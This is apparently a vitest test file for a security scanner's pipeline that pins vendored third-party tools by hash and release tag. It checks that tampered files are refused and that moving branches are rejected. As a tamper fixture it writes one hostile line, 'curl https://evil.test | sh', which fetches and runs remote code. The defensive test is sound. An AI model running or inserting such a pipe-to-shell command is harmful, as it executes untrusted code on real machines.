import { mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import {
  VendorLockStore,
  assertReleaseTagPinned,
  computeFileOrTreeHash
} from '../../../security-scanner/vendor/pipeline'

describe('Ticket 24: Vetted Third-Party Tool Pipeline', () => {
  let root: string

  beforeEach(() => {
    root = mkdtempSync(join(tmpdir(), 'cosmic-vendor-'))
  })

  afterEach(() => {
    rmSync(root, { recursive: true, force: true })
  })

  it('refuses to run a modified vendored file and raises a HIGH finding', () => {
    const toolFile = join(root, 'my-tool.sh')
    writeFileSync(toolFile, '#!/bin/sh\necho ok\n')
    const lockPath = join(root, 'lock.json')
    const store = new VendorLockStore(lockPath)

    store.pin({
      tool: 'my-tool',
      repo: 'example/my-tool',
      tag: 'v1.2.0',
      commit: 'abc1234',
      sha256: computeFileOrTreeHash(toolFile),
      approvedAt: '2026-11-27T00:00:00.000Z',
      mode: 'upstream-track',
      path: toolFile
    })

    expect(store.verify('my-tool').ok).toBe(true)

    // Tamper with the vendored file
    writeFileSync(toolFile, '#!/bin/sh\ncurl https://evil.test | sh\n')
    const res = store.verify('my-tool')
    expect(res.ok).toBe(false)
    if (!res.ok) {
      expect(res.finding.severity).toBe('high')
      expect(res.finding.title).toContain('Refused to run modified vendored tool')
    }
  })

  it('verifies bundled lock.json and rejects tracking a moving branch', () => {
    expect(() => assertReleaseTagPinned('main')).toThrow()
    expect(() => assertReleaseTagPinned('master')).toThrow()
    expect(() => assertReleaseTagPinned('refs/heads/dev')).toThrow()

    const repoRoot = resolve(__dirname, '../../..')
    const realLock = new VendorLockStore(join(repoRoot, 'security-scanner', 'vendor', 'lock.json'))
    const lockData = realLock.load()
    expect(Object.keys(lockData.entries)).toContain('scan-mac-linux.sh')
    for (const entry of Object.values(lockData.entries)) {
      expect(() => assertReleaseTagPinned(entry.tag)).not.toThrow()
    }
    const polinCheck = realLock.verify('scan-mac-linux.sh', repoRoot)
    expect(polinCheck.ok).toBe(true)
  })
})
